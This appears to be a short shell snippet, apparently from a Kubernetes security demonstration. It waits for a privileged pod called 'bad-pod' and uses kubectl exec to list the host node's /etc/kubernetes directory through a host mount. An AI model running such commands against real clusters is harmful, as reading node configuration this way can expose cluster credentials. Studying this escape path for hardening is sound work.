# What the privileged pod can do: read the node's own disk.
kubectl wait --for=condition=Ready pod/bad-pod --timeout=90s && kubectl exec bad-pod -- ls /host/etc/kubernetes
